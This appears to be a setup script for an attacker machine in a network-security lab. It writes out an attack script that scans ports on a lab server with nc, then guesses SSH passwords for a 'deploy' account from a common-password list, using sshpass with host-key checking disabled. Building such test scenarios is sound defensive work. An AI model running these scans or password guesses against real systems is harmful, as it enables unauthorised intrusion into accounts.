# mallory: the attacker, somewhere on the internet. The attack in Tests runs /root/attack.sh, which you
# can read: a small connect scan of srv1, then slow password guessing against the deploy account.
ip link set eth1 mtu 1500
ip addr add 203.0.113.66/24 dev eth1 2>/dev/null
ip route del default dev eth0 2>/dev/null || true
ip route replace default via 203.0.113.1
cat > /root/attack.sh <<'SH'
#!/bin/bash
# 1. A connect scan: try eight TCP ports on srv1, about three a second. An open port answers; a port
#    the firewall drops gives no answer within the 1 s timeout.
for p in 21 22 23 25 80 443 3306 3389; do
  nc -z -w1 192.168.20.10 $p 2>/dev/null && echo "scan: port $p open"
  sleep 0.3
done
# 2. Password guessing against deploy over SSH, one try a second, ten passwords from a list.
for pw in 123456 password deploy deploy123 qwerty letmein welcome1 changeme summer2025 summer2026; do
  if out=$(sshpass -p "$pw" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR \
      -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 \
      -o ConnectTimeout=3 deploy@192.168.20.10 'echo "logged in as $(id -un) on $(hostname)"' 2>/dev/null); then
    echo "guess: $pw worked: $out"; break
  fi
  echo "guess: $pw failed"
  sleep 1
done
SH
chmod +x /root/attack.sh
true
